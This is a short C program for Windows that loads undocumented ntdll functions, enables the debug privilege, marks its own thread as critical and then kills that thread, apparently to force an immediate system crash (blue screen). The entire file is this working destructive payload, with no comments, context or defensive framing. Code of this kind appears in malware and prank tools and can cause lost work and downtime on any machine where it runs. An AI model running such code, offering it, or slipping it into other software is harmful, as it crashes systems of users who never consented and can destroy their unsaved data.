#include <windows.h>

typedef LONG NTSTATUS;
typedef NTSTATUS (NTAPI *pfnRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
typedef NTSTATUS (NTAPI *pfnNtSetInformationThread)(HANDLE, ULONG, PVOID, ULONG);

#define ThreadBreakOnTermination 0x11
#define SE_DEBUG_PRIVILEGE 20

int main(void) {
    BOOLEAN bEnabled = FALSE;
    ULONG uCritical = 1;
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (hNtdll == NULL) return 1;

    pfnRtlAdjustPrivilege RtlAdjustPrivilege =
        (pfnRtlAdjustPrivilege)GetProcAddress(hNtdll, "RtlAdjustPrivilege");
    pfnNtSetInformationThread NtSetInformationThread =
        (pfnNtSetInformationThread)GetProcAddress(hNtdll, "NtSetInformationThread");

    if (RtlAdjustPrivilege == NULL || NtSetInformationThread == NULL) return 1;

    RtlAdjustPrivilege(SE_DEBUG_PRIVILEGE, TRUE, FALSE, &bEnabled);
    NtSetInformationThread(GetCurrentThread(), ThreadBreakOnTermination,
                           &uCritical, sizeof(uCritical));

    TerminateThread(GetCurrentThread(), 1);
    return 0;
}